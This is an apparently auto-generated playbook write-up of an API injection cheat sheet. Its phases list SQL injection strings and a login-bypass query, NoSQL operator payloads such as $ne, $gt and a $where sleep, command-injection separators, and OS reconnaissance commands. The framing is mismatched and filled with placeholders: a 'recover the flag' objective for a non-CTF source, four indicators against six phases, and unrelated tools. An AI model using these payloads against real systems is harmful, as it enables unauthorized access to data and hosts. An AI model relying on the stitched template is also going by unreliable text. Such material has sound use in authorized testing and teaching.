# NoSQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2847F805AA1C617D`
> Repository: GTekSD/SUASS
> Original path: API Security/Injection Attack.md
> Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/API%20Security/Injection%20Attack.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Injection Attack Fuzzing APIs is the process of sending various types of input to an endpoint to provoke an unintended response. The payloads used for fuzzing include symbols, numbers, system commands, SQL queries, NoSQL queries, emojis, hexadecimal, boolean statements, and more. Essentially, you want any payload that the API may not be programmed to handle to cause the API to send a verbose response or to cause the application to behave adversely. If an endpoint does not sanitize or validate user input then the right payload could cause a verbose response, a delay in processing time, an internal server error, or an error with the database. You should attempt fuzzing against all potential inputs and especially within the following: Headers Query string parameters Parameters in POST/PUT requests After sending your fuzzing requests, search for responses that contain a verbose error message

## Concept

Injection Attack Fuzzing APIs is the process of sending various types of input to an endpoint to provoke an unintended response. The payloads used for fuzzing include symbols, numbers, system commands, SQL queries, NoSQL queries, emojis, hexadecimal, boolean statements, and more. Essentially, you want any payload that the API may not be programmed to handle to cause the API to send a verbose response or to cause the application to behave adversely. If an endpoint does not sanitize or validate user input then the right payload could cause a verbose response, a delay in processing time, an internal server error, or an error with the database. You should attempt fuzzing against all potential inputs and especially within the following: Headers Query string parameters Parameters in POST/PUT requests After sending your fuzzing requests, search for responses that contain a verbose error message

## Objective

Reproduce the documented solution for NoSQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, burpsuite, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
'
''
;%00
--
-- -
""
;
' OR '1
' OR 1 -- -
" OR "" = "
" OR 1 = 1 -- -
' OR '' = '
OR 1=1

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
SELECT * FROM userdb WHERE username = 'hAPI_hacker' AND password = <REDACTED_SECRET>'

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
SELECT * FROM userdb WHERE username = 'hAPI_hacker' OR 1=1-- -

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** $gt 
{"$gt":""}
{"$gt":-1}
$ne
{"$ne":""}
{"$ne":-1}
$nin
{"$nin":1}
{"$nin":[1]}
{"$where":  "sleep(1000)"}

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
|
||
&
&&
'
"
;
'"

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
Operating system

#Windows
ipconfig ---> shows the network configuration
dir      ---> prints the contents of a directory
ver      ---> prints the operating system and version
whoami   ---> prints the current user

#Linux
ifconfig ---> shows the network configuration
ls       ---> prints the contents of a directory
pwd      ---> prints the current working directory
whoami   ---> prints the current user

## Source

- Repository: `GTekSD/SUASS`
- Path: `API Security/Injection Attack.md`
- Commit: `3b34d746d7d4b257c1a040763e0c6d3611decd3d`
- URL: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/API%20Security/Injection%20Attack.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
